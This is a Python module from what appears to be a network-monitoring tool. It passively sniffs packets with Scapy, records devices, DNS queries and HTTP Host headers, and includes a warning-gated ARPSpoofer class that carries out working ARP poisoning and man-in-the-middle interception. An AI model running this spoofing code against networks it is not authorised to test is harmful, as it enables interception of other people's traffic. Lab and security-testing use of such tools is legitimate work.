"""
sniffer.py - Core packet sniffing engine using Scapy.

Passive mode: listens promiscuously and parses every packet.
Active mode:  optional ARP spoofing (MITM) - clearly gated behind a flag.

[!] ARP SPOOFING IS ONLY LEGAL ON NETWORKS AND DEVICES YOU OWN OR
    HAVE EXPLICIT WRITTEN PERMISSION TO TEST. [!]
"""

import threading
import time
from datetime import datetime
from typing import Callable, Optional

from colorama import Fore, Style

import database as db
import utils


# ── Shared in-memory state (thread-safe) ─────────────────────────────────────

class SnifferState:
    """Lightweight shared-memory stats updated by the sniffer thread."""

    def __init__(self):
        self._lock = threading.Lock()
        self.packet_count  = 0
        self.bytes_total   = 0
        self.protocol_counts: dict[str, int] = {}
        self.device_bytes: dict[str, dict]   = {}  # mac -> {out, in}
        self.new_device_alerts: list[dict]   = []
        self.running = False

    def add_packet(self, src_mac: str, dst_mac: str, protocol: str, length: int):
        with self._lock:
            self.packet_count += 1
            self.bytes_total  += length
            self.protocol_counts[protocol] = self.protocol_counts.get(protocol, 0) + 1

            # per-device bytes out
            if src_mac and src_mac != "ff:ff:ff:ff:ff:ff":
                entry = self.device_bytes.setdefault(src_mac, {"out": 0, "in": 0})
                entry["out"] += length

            # per-device bytes in
            if dst_mac and dst_mac != "ff:ff:ff:ff:ff:ff":
                entry = self.device_bytes.setdefault(dst_mac, {"out": 0, "in": 0})
                entry["in"] += length

    def add_alert(self, device: dict):
        with self._lock:
            self.new_device_alerts.append(device)
            # keep only last 50
            self.new_device_alerts = self.new_device_alerts[-50:]

    def snapshot(self) -> dict:
        with self._lock:
            return {
                "packet_count":   self.packet_count,
                "bytes_total":    self.bytes_total,
                "protocol_counts": dict(self.protocol_counts),
                "device_bytes":   {k: dict(v) for k, v in self.device_bytes.items()},
                "alerts":         list(self.new_device_alerts),
                "running":        self.running,
            }


STATE = SnifferState()


# ── Packet callback ───────────────────────────────────────────────────────────

def _handle_packet(pkt, on_new_device: Optional[Callable] = None):
    """Called for every captured packet. Parses and stores relevant fields."""
    try:
        from scapy.layers.l2 import Ether, ARP
        from scapy.layers.inet import IP, TCP, UDP, ICMP
        from scapy.layers.dns import DNS, DNSQR

        length   = len(pkt)
        src_mac  = dst_mac = ""
        src_ip   = dst_ip  = ""
        protocol = "OTHER"
        src_port = dst_port = 0
        info     = ""

        # ── Layer 2 ──────────────────────────────────────────────────────────
        if pkt.haslayer(Ether):
            src_mac = pkt[Ether].src.lower()
            dst_mac = pkt[Ether].dst.lower()

        # ── ARP  ─────────────────────────────────────────────────────────────
        if pkt.haslayer(ARP):
            protocol = "ARP"
            arp = pkt[ARP]
            mac = arp.hwsrc.lower()
            ip  = arp.psrc
            if mac and ip and mac != "00:00:00:00:00:00":
                vendor   = utils.mac_to_vendor(mac)
                hostname = utils.resolve_hostname(ip)
                is_new   = db.upsert_device(mac, ip, hostname, vendor)
                STATE.add_packet(src_mac, dst_mac, protocol, length)
                if is_new:
                    alert = {"mac": mac, "ip": ip, "vendor": vendor, "hostname": hostname}
                    STATE.add_alert(alert)
                    print(
                        Fore.YELLOW +
                        f"  [!] NEW DEVICE -> {ip:16s}  {mac}  {vendor}" +
                        Style.RESET_ALL
                    )
                    if on_new_device:
                        on_new_device(alert)
            return

        # ── IP ────────────────────────────────────────────────────────────────
        if pkt.haslayer(IP):
            src_ip = pkt[IP].src
            dst_ip = pkt[IP].dst
            proto_num = pkt[IP].proto
            protocol  = utils.proto_name(proto_num)

            # Update device table for source IP — but ONLY for local addresses.
            # On a router/hotspot, inbound packets carry a local src_mac (the
            # gateway) with a REMOTE src_ip (e.g. a Google server); recording
            # those would pollute the device list with internet IPs.
            if src_mac and utils.is_local_ip(src_ip):
                vendor   = utils.mac_to_vendor(src_mac)
                hostname = utils.resolve_hostname(src_ip)
                is_new   = db.upsert_device(src_mac, src_ip, hostname, vendor)
                if is_new:
                    alert = {"mac": src_mac, "ip": src_ip, "vendor": vendor, "hostname": hostname}
                    STATE.add_alert(alert)
                    print(
                        Fore.YELLOW +
                        f"  [!] NEW DEVICE -> {src_ip:16s}  {src_mac}  {vendor}" +
                        Style.RESET_ALL
                    )
                    if on_new_device:
                        on_new_device(alert)

            # ── TCP ───────────────────────────────────────────────────────────
            if pkt.haslayer(TCP):
                src_port = pkt[TCP].sport
                dst_port = pkt[TCP].dport
                svc = utils.port_service(dst_port) or utils.port_service(src_port)
                protocol = svc if svc not in (str(src_port), str(dst_port)) else "TCP"

                # Extract HTTP Host header if visible
                try:
                    raw = bytes(pkt[TCP].payload)
                    if raw.startswith(b"GET ") or raw.startswith(b"POST ") or raw.startswith(b"HEAD "):
                        for line in raw.split(b"\r\n"):
                            if line.lower().startswith(b"host:"):
                                info = line.decode(errors="ignore").strip()
                                break
                except Exception:
                    pass

            # ── UDP ───────────────────────────────────────────────────────────
            elif pkt.haslayer(UDP):
                src_port = pkt[UDP].sport
                dst_port = pkt[UDP].dport
                svc = utils.port_service(dst_port) or utils.port_service(src_port)
                protocol = svc if svc not in (str(src_port), str(dst_port)) else "UDP"

            # ── DNS ───────────────────────────────────────────────────────────
            if pkt.haslayer(DNS) and pkt.haslayer(DNSQR):
                qname = pkt[DNSQR].qname
                if isinstance(qname, bytes):
                    qname = qname.decode(errors="ignore").rstrip(".")
                qtype = pkt[DNSQR].qtype
                qtype_str = {1:"A", 28:"AAAA", 5:"CNAME", 15:"MX", 16:"TXT"}.get(qtype, str(qtype))
                db.insert_dns(src_ip, qname, qtype_str)
                info = f"DNS {qtype_str} {qname}"
                protocol = "DNS"

        STATE.add_packet(src_mac, dst_mac, protocol, length)

        # Persist packet metadata (throttled: every 5th packet to reduce I/O)
        if STATE.packet_count % 5 == 0:
            db.insert_packet(src_mac, dst_mac, src_ip, dst_ip, protocol,
                             src_port, dst_port, length, info)

    except Exception as e:
        # Never crash the sniffer on a malformed packet
        pass


# ── Bandwidth flush thread ────────────────────────────────────────────────────

class _BandwidthFlusher(threading.Thread):
    """Periodically writes per-device byte counters to the DB."""

    def __init__(self, interval: int = 10):
        super().__init__(daemon=True)
        self.interval = interval
        self._stop = threading.Event()

    def run(self):
        while not self._stop.wait(self.interval):
            snap = STATE.snapshot()
            for mac, bw in snap["device_bytes"].items():
                db.record_bandwidth(mac, bw["out"], bw["in"])

    def stop(self):
        self._stop.set()


# ── Main sniffer class ────────────────────────────────────────────────────────

class PacketSniffer(threading.Thread):
    """
    Runs Scapy sniff() in a background thread.
    Passive by default (promisc=True, no packet injection).
    """

    def __init__(self, iface: str, bpf_filter: str = "", on_new_device=None):
        super().__init__(daemon=True, name="PacketSniffer")
        self.iface         = iface
        self.bpf_filter    = bpf_filter
        self.on_new_device = on_new_device
        self._stop_evt     = threading.Event()
        self._flusher      = _BandwidthFlusher()

    def run(self):
        from scapy.sendrecv import sniff

        STATE.running = True
        self._flusher.start()

        print(Fore.GREEN + f"[*] Passive sniffer started on {self.iface}" + Style.RESET_ALL)

        sniff(
            iface     = self.iface,
            prn       = lambda pkt: _handle_packet(pkt, self.on_new_device),
            filter    = self.bpf_filter,
            store     = False,
            stop_filter = lambda _: self._stop_evt.is_set(),
        )
        STATE.running = False
        print(Fore.YELLOW + "[-] Sniffer stopped." + Style.RESET_ALL)

    def stop(self):
        self._stop_evt.set()
        self._flusher.stop()


# ── ADVANCED: ARP Spoof / MITM ────────────────────────────────────────────────
# !! WARNING !!
# The following code performs ARP poisoning, which redirects traffic through
# this machine. THIS IS ILLEGAL on networks you do not own or have explicit
# written authorisation to test.
#
# USE ONLY IN:
#   - Your own home lab
#   - A virtual machine environment you control entirely
#   - A CTF / penetration testing lab with written authorisation
#
# Misuse may violate the Computer Fraud and Abuse Act (US), Computer Misuse
# Act (UK), and equivalent laws worldwide.
# ─────────────────────────────────────────────────────────────────────────────

class ARPSpoofer(threading.Thread):
    """
    ADVANCED MODE - ARP poisoning / MITM.
    Poisons ARP caches of `target_ip` and the gateway to intercept traffic.

    !! ONLY USE ON DEVICES AND NETWORKS YOU OWN !!
    """

    WARNING = (
        "\n" +
        Fore.RED + "█" * 60 + Style.RESET_ALL + "\n"
        + Fore.RED + "  [!] ARP SPOOF / MITM - ADVANCED MODE ACTIVE [!]\n" + Style.RESET_ALL
        + Fore.RED + "  THIS IS ONLY LEGAL ON NETWORKS YOU OWN OR HAVE\n" + Style.RESET_ALL
        + Fore.RED + "  EXPLICIT WRITTEN PERMISSION TO AUDIT.\n" + Style.RESET_ALL
        + Fore.RED + "  MISUSE IS A CRIMINAL OFFENCE IN MOST JURISDICTIONS.\n" + Style.RESET_ALL
        + Fore.RED + "█" * 60 + Style.RESET_ALL + "\n"
    )

    def __init__(self, target_ip: str, gateway_ip: str, iface: str):
        super().__init__(daemon=True, name="ARPSpoofer")
        print(self.WARNING)
        self.target_ip  = target_ip
        self.gateway_ip = gateway_ip
        self.iface      = iface
        self._stop_evt  = threading.Event()

    def _get_mac(self, ip: str) -> Optional[str]:
        from scapy.layers.l2 import ARP, Ether
        from scapy.sendrecv import srp
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            iface=self.iface, timeout=2, verbose=False
        )
        for _, r in ans:
            return r.hwsrc
        return None

    def _spoof(self, target_ip: str, spoof_ip: str):
        from scapy.layers.l2 import ARP
        from scapy.sendrecv import send
        target_mac = self._get_mac(target_ip)
        if target_mac:
            send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip),
                 iface=self.iface, verbose=False)

    def _restore(self, dest_ip: str, src_ip: str):
        from scapy.layers.l2 import ARP, Ether
        from scapy.sendrecv import send
        dest_mac = self._get_mac(dest_ip)
        src_mac  = self._get_mac(src_ip)
        if dest_mac and src_mac:
            send(ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=src_ip, hwsrc=src_mac),
                 count=5, iface=self.iface, verbose=False)

    def run(self):
        print(Fore.RED + f"[ARP-SPOOF] Targeting {self.target_ip} via gateway {self.gateway_ip}" + Style.RESET_ALL)
        # Enable IP forwarding so traffic actually flows
        import subprocess, platform
        if platform.system() == "Darwin":
            subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=1"], check=False)
        elif platform.system() == "Linux":
            subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], check=False)

        while not self._stop_evt.is_set():
            self._spoof(self.target_ip, self.gateway_ip)
            self._spoof(self.gateway_ip, self.target_ip)
            time.sleep(1.5)

    def stop(self):
        self._stop_evt.set()
        print(Fore.YELLOW + "[ARP-SPOOF] Restoring ARP tables..." + Style.RESET_ALL)
        self._restore(self.target_ip, self.gateway_ip)
        self._restore(self.gateway_ip, self.target_ip)
        print(Fore.GREEN + "[ARP-SPOOF] ARP tables restored." + Style.RESET_ALL)
